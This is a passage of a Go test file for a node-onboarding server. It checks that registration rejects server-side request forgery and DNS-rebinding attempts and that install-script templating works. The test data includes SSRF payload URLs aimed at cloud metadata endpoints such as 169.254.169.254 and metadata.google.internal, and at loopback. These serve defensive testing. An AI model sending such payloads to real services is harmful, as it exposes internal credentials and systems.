		{"remote_peer_cross_lan_ip", "https://192.0.2.20:18789", "https", "192.0.2.10:12345"},
		{"remote_peer_hostname", "https://node.example.com:18789", "https", "192.0.2.10:12345"},
		{"tailscale_magicdns_rejected", "http://mybox.ts.net:18789", "tailscale", "192.0.2.10:12345"},
		{"tailscale_non_cgnat_rejected", "http://192.168.1.20:18789", "tailscale", "192.0.2.10:12345"},
	}
	for _, tc := range rejected {
		if err := validateRegistrationURL(tc.rawURL, tc.transport, tc.remote); err == nil {
			t.Fatalf("validateRegistrationURL(%s: %q, %q, %q) unexpectedly succeeded", tc.name, tc.rawURL, tc.transport, tc.remote)
		}
	}

	allowed := []struct {
		name      string
		rawURL    string
		transport string
		remote    string
	}{
		{"loopback_v4_from_v4", "http://127.0.0.1:18789", "", "127.0.0.1:12345"},
		{"loopback_v6_from_v4", "http://[::1]:18789", "", "127.0.0.1:12345"},
		{"loopback_v6_from_v6", "http://[::1]:18789", "", "[::1]:12345"},
		{"loopback_mapped_from_v4", "http://[::ffff:127.0.0.1]:18789", "", "127.0.0.1:12345"},
		{"loopback_localhost", "http://localhost:18789", "", "127.0.0.1:12345"},
		{"loopback_sub_localhost", "http://node.localhost:18789", "", "127.0.0.1:12345"},
		{"remote_matching_https_slash", "https://192.0.2.10:18789/", "https", "192.0.2.10:12345"},
		{"remote_mapped_peer_matching", "https://192.0.2.10:18789", "https", "[::ffff:192.0.2.10]:12345"},
		{"tailscale_v4", "http://100.101.20.30:18789", "tailscale", "192.0.2.10:12345"},
		{"tailscale_v6", "http://[fd7a:115c:a1e0::1]:18789", "tailscale", "192.0.2.10:12345"},
	}
	for _, tc := range allowed {
		if err := validateRegistrationURL(tc.rawURL, tc.transport, tc.remote); err != nil {
			t.Fatalf("validateRegistrationURL(%s: %q, %q, %q) failed: %v", tc.name, tc.rawURL, tc.transport, tc.remote, err)
		}
	}

	// 2. HTTP POST /register rejects SSRF without consuming invite or writing nodes.json,
	//    and accepts [::1] from loopback peer.
	a := newTestApp(t)
	h := a.handler()
	headers := map[string]string{"X-Onboard-Invite": testInvite}
	for _, reqCase := range []struct {
		remote string
		body   string
	}{
		{"127.0.0.1:12345", `{"invite":"` + testInvite + `","name":"ssrf","token":"t","url":"http://[::ffff:169.254.169.254]:80","transport":"legacy-http"}`},
		{"127.0.0.1:12345", `{"invite":"` + testInvite + `","name":"ssrf","token":"t","url":"http://metadata.google.internal:80","transport":"legacy-http"}`},
		{"192.0.2.10:12345", `{"invite":"` + testInvite + `","name":"ssrf","token":"t","url":"http://[::1]:18789"}`},
		{"192.0.2.10:12345", `{"invite":"` + testInvite + `","name":"ssrf","token":"t","url":"https://192.0.2.99:18789","transport":"https"}`},
	} {
		res := doRequestFrom(t, h, http.MethodPost, "/register", reqCase.remote, headers, reqCase.body)
		if res.Code != http.StatusBadRequest {
			t.Fatalf("SSRF POST /register remote=%s body=%s got %d (%s), want 400", reqCase.remote, reqCase.body, res.Code, res.Body.String())
		}
	}
	nf, err := a.load()
	if err != nil {
		t.Fatal(err)
	}
	if len(nf.Bootstrap.Invites) != 1 || nf.Bootstrap.Invites[0] != testInvite || len(nf.Nodes) != 1 {
		t.Fatalf("rejected SSRF mutated nodes/invites: %+v", nf)
	}
	// [::1] from loopback peer succeeds and consumes invite.
	resV6Loop := doRequestFrom(t, h, http.MethodPost, "/register", "127.0.0.1:12345", headers, `{"invite":"`+testInvite+`","name":"v6loop","token":"tok","url":"http://[::1]:1"}`)
	if resV6Loop.Code != http.StatusOK {
		t.Fatalf("[::1] from loopback /register = %d (%s), want 200", resV6Loop.Code, resV6Loop.Body.String())
	}

	// 3. Connect-time Dialer.Control defense-in-depth checks.
	var loopbackHits atomic.Int32
	loopSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		loopbackHits.Add(1)
		w.WriteHeader(http.StatusOK)
	}))
	defer loopSrv.Close()

	// Non-loopback peer cannot trigger a dial to loopback URL even in verifyNodeTokenForPeer.
	if reachable, ok := verifyNodeTokenForPeer(loopSrv.URL, "tok", "192.0.2.10"); reachable || ok || loopbackHits.Load() != 0 {
		t.Fatalf("verifyNodeTokenForPeer dialed loopback for remote peer: reachable=%v ok=%v hits=%d", reachable, ok, loopbackHits.Load())
	}
	// Loopback peer targeting loopback URL succeeds.
	if reachable, ok := verifyNodeTokenForPeer(loopSrv.URL, "tok", "127.0.0.1"); !reachable || !ok || loopbackHits.Load() != 1 {
		t.Fatalf("verifyNodeTokenForPeer loopback->loopback failed: reachable=%v ok=%v hits=%d", reachable, ok, loopbackHits.Load())
	}
	// Direct Dialer.Control check: DNS rebinding from non-loopback hostname to 127.0.0.1 or metadata fails closed.
	for _, tc := range []struct {
		addr        string
		peerLoop    bool
		urlHostLoop bool
	}{
		{"127.0.0.1:18789", true, false},
		{"[::1]:18789", true, false},
		{"127.0.0.1:18789", false, true},
		{"169.254.169.254:80", true, false},
		{"[::ffff:169.254.169.254]:80", true, false},
		{"100.100.100.200:80", true, false},
		{"100.100.100.1:80", true, false},
		{"[::ffff:100.100.100.200]:80", true, false},
		{"[fd00:ec2::254]:80", true, false},
		{"0.0.0.0:18789", true, false},
		{"240.0.0.1:18789", true, false},
		{"[fe80::1%en0]:18789", true, false},
		{"10.0.0.5:18789", true, true},
	} {
		if err := checkRegistrationDialAddress(tc.addr, tc.peerLoop, tc.urlHostLoop); err == nil {
			t.Fatalf("checkRegistrationDialAddress(%q, peerLoop=%v, urlHostLoop=%v) unexpectedly allowed dial", tc.addr, tc.peerLoop, tc.urlHostLoop)
		}
	}
}

func TestRegisterSSRFVectorsFromContract(t *testing.T) {
	raw, err := os.ReadFile(filepath.Join("..", "..", "contracts", "ssrf-vectors.json"))
	if err != nil {
		t.Fatalf("read shared ssrf-vectors.json: %v", err)
	}
	var doc struct {
		Version int `json:"version"`
		Cases   []struct {
			Name           string `json:"name"`
			URL            string `json:"url"`
			Transport      string `json:"transport"`
			RemoteAddr     string `json:"remoteAddr"`
			Allow          bool   `json:"allow"`
			ErrorSubstring string `json:"errorSubstring"`
			CanonicalURL   string `json:"canonicalUrl"`
		} `json:"cases"`
	}
	if err := json.Unmarshal(raw, &doc); err != nil {
		t.Fatalf("parse ssrf-vectors.json: %v", err)
	}
	if doc.Version != 1 || len(doc.Cases) == 0 {
		t.Fatalf("unexpected ssrf-vectors.json header/cases: version=%d count=%d", doc.Version, len(doc.Cases))
	}
	for _, tc := range doc.Cases {
		tc := tc
		t.Run(tc.Name, func(t *testing.T) {
			err := validateRegistrationURL(tc.URL, tc.Transport, tc.RemoteAddr)
			if tc.Allow {
				if err != nil {
					t.Fatalf("expected allow=true for (%q, %q, %q), got err=%v", tc.URL, tc.Transport, tc.RemoteAddr, err)
				}
				canon := canonicalizeRegistrationURL(tc.URL)
				if tc.CanonicalURL != "" && canon != tc.CanonicalURL {
					t.Fatalf("canonicalizeRegistrationURL(%q) = %q, want %q", tc.URL, canon, tc.CanonicalURL)
				}
				if err := validateRegistrationTransport(canon, tc.Transport); err != nil {
					t.Fatalf("canonicalized URL %q failed validateRegistrationTransport(%q): %v", canon, tc.Transport, err)
				}
				return
			}
			if err == nil {
				t.Fatalf("expected allow=false for (%q, %q, %q), but validateRegistrationURL succeeded", tc.URL, tc.Transport, tc.RemoteAddr)
			}
			if tc.ErrorSubstring != "" && !strings.Contains(err.Error(), tc.ErrorSubstring) {
				t.Fatalf("error %q missing expected substring %q", err.Error(), tc.ErrorSubstring)
			}
		})
	}
}

func TestOnboardingVectorsFromContract(t *testing.T) {
	raw, err := os.ReadFile(filepath.Join("..", "..", "contracts", "onboarding-vectors.json"))
	if err != nil {
		t.Fatalf("read shared onboarding-vectors.json: %v", err)
	}
	var doc struct {
		Version         int `json:"version"`
		AssetSignatures []struct {
			Name        string `json:"name"`
			Token       string `json:"token"`
			Node        string `json:"node"`
			Binary      string `json:"binary"`
			Exp         string `json:"exp"`
			ExpectedHex string `json:"expectedHex"`
		} `json:"assetSignatures"`
		ServerHosts []struct {
			Name  string `json:"name"`
			Host  string `json:"host"`
			Allow bool   `json:"allow"`
		} `json:"serverHosts"`
		BinaryNames []struct {
			Name  string `json:"name"`
			Allow bool   `json:"allow"`
		} `json:"binaryNames"`
		ScriptPlaceholders []string `json:"scriptPlaceholders"`
		HTTPRoutes         []struct {
			Name           string `json:"name"`
			Method         string `json:"method"`
			Path           string `json:"path"`
			HostHeader     string `json:"hostHeader"`
			InviteHeader   string `json:"inviteHeader"`
			ExpectedStatus int    `json:"expectedStatus"`
			BodyContains   string `json:"bodyContains"`
		} `json:"httpRoutes"`
	}
	if err := json.Unmarshal(raw, &doc); err != nil {
		t.Fatalf("parse onboarding-vectors.json: %v", err)
	}
	if doc.Version != 1 || len(doc.AssetSignatures) == 0 || len(doc.ServerHosts) == 0 || len(doc.HTTPRoutes) == 0 {
		t.Fatalf("unexpected onboarding-vectors.json header/cases: version=%d", doc.Version)
	}

	for _, vec := range doc.AssetSignatures {
		if got := nodeAssetSignature(vec.Token, vec.Node, vec.Binary, vec.Exp); got != vec.ExpectedHex {
			t.Fatalf("%s: nodeAssetSignature = %q, want %q", vec.Name, got, vec.ExpectedHex)
		}
	}
	for _, vec := range doc.ServerHosts {
		if got := isSafeServerHost(vec.Host); got != vec.Allow {
			t.Fatalf("%s: isSafeServerHost(%q) = %v, want %v", vec.Name, vec.Host, got, vec.Allow)
		}
	}
	for _, vec := range doc.BinaryNames {
		if got := binName.MatchString(vec.Name); got != vec.Allow {
			t.Fatalf("binName.MatchString(%q) = %v, want %v", vec.Name, got, vec.Allow)
		}
	}

	root := t.TempDir()
	placeholderProbe := strings.Join(doc.ScriptPlaceholders, "|")
	if err := os.WriteFile(filepath.Join(root, "install.sh"), []byte("SRV={{SERVER}} INV={{INVITE}} SCH={{SCHEME}} ALL="+placeholderProbe), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(root, "install.ps1"), []byte("PS_SRV={{SERVER}} INV={{INVITE}} ALL="+placeholderProbe), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(root, "node-agent-linux-amd64"), []byte("elf-binary"), 0o755); err != nil {
		t.Fatal(err)
	}
	cfgPath := filepath.Join(root, "nodes.json")
	nowMs := time.Now().UnixMilli()
	cfgJSON, err := json.Marshal(map[string]any{
		"nodes": []any{},
		"bootstrap": map[string]any{
			"agentDir": root,
			"invites":  []string{"CLAM-VALID1", "CLAM-EXPIRED"},
			"inviteExpiries": map[string]int64{
				"CLAM-VALID1":  nowMs + 3_600_000,
				"CLAM-EXPIRED": nowMs - 10_000,
			},
		},
	})
	if err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(cfgPath, cfgJSON, 0o600); err != nil {
		t.Fatal(err)
	}

	a := &app{
		agentDir:    root,
		nodesFile:   cfgPath,
		scheme:      "http",
		inviteFails: make(map[string]rateState),
	}
	srv := a.handler()

	for _, route := range doc.HTTPRoutes {
		route := route
		t.Run(route.Name, func(t *testing.T) {
			req := httptest.NewRequest(route.Method, "http://127.0.0.1:9200"+route.Path, nil)
			req.RemoteAddr = "192.168.50.20:54321"
			if route.HostHeader != "" {
				req.Host = route.HostHeader
			}
			if route.InviteHeader != "" {
				req.Header.Set("X-Onboard-Invite", route.InviteHeader)
			}
			rec := httptest.NewRecorder()
			srv.ServeHTTP(rec, req)
			if rec.Code != route.ExpectedStatus {
				t.Fatalf("%s: status = %d, want %d (body=%s)", route.Name, rec.Code, route.ExpectedStatus, rec.Body.String())
			}
			if route.BodyContains != "" {
				body := rec.Body.String()
				if !strings.Contains(body, route.BodyContains) {
					t.Fatalf("%s: body %q missing %q", route.Name, body, route.BodyContains)
				}
				for _, ph := range doc.ScriptPlaceholders {
					if strings.Contains(body, ph) {
						t.Fatalf("%s: unreplaced placeholder %q in %q", route.Name, ph, body)
					}
				}
			}
		})
	}
}
